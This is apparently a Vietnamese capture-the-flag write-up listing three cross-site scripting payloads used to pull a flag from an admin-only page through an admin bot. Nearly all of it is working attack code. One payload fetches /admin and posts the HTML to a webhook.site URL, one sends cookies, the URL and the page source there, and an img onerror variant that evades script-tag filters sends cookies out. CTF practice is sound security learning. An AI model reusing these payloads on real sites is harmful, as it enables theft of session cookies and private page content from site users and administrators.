# XSS Leak Payload Summary

Bài toán: Lấy Flag từ trang `/admin` khi Admin bot truy cập tin nhắn của bạn.

## Payload 1: Lấy HTML của một trang nội bộ (Sử dụng fetch và Base64)
Đây là payload đã giúp lấy được Flag thành công. Nó truy cập vào endpoint `/admin`, mã hóa Base64 nội dung HTML và gửi về Webhook.

```html
<script>
    fetch('/admin')
        .then(response => response.text())
        .then(html => {
            fetch('https://webhook.site/0932f453-4fa5-42b5-9eb7-22df335e6c73', {
                method: 'POST',
                body: JSON.stringify({
                    path: '/admin', 
                    data: btoa(unescape(encodeURIComponent(html)))
                })
            });
        })
        .catch(e => {
            fetch('https://webhook.site/0932f453-4fa5-42b5-9eb7-22df335e6c73/?err=' + btoa(e.toString()));
        });
</script>
```

## Payload 2: Lấy thông tin tổng hợp (Cookie, URL, HTML)
Payload này hữu ích để thăm dò nhanh nhiều thông tin cùng lúc.

```html
<script>
    (function() {
        var data = {
            cookie: btoa(document.cookie || "no_cookie"),
            url: btoa(location.href),
            html: btoa(unescape(encodeURIComponent(document.documentElement.outerHTML)))
        };
        fetch('https://webhook.site/0932f453-4fa5-42b5-9eb7-22df335e6c73', {
            method: 'POST',
            mode: 'no-cors',
            body: JSON.stringify(data)
        });
    })();
</script>
```

## Payload 3: Bypass đơn giản bằng thẻ <img>
Dùng khi mã nguồn bị lọc mất thẻ `<script>`.

```html
<img src=x onerror="fetch('https://webhook.site/0932f453-4fa5-42b5-9eb7-22df335e6c73/?c='+btoa(document.cookie))">
```

---
**Flag tìm được:** `FLAG{xss_leak_vibe_dashboard_2026}`
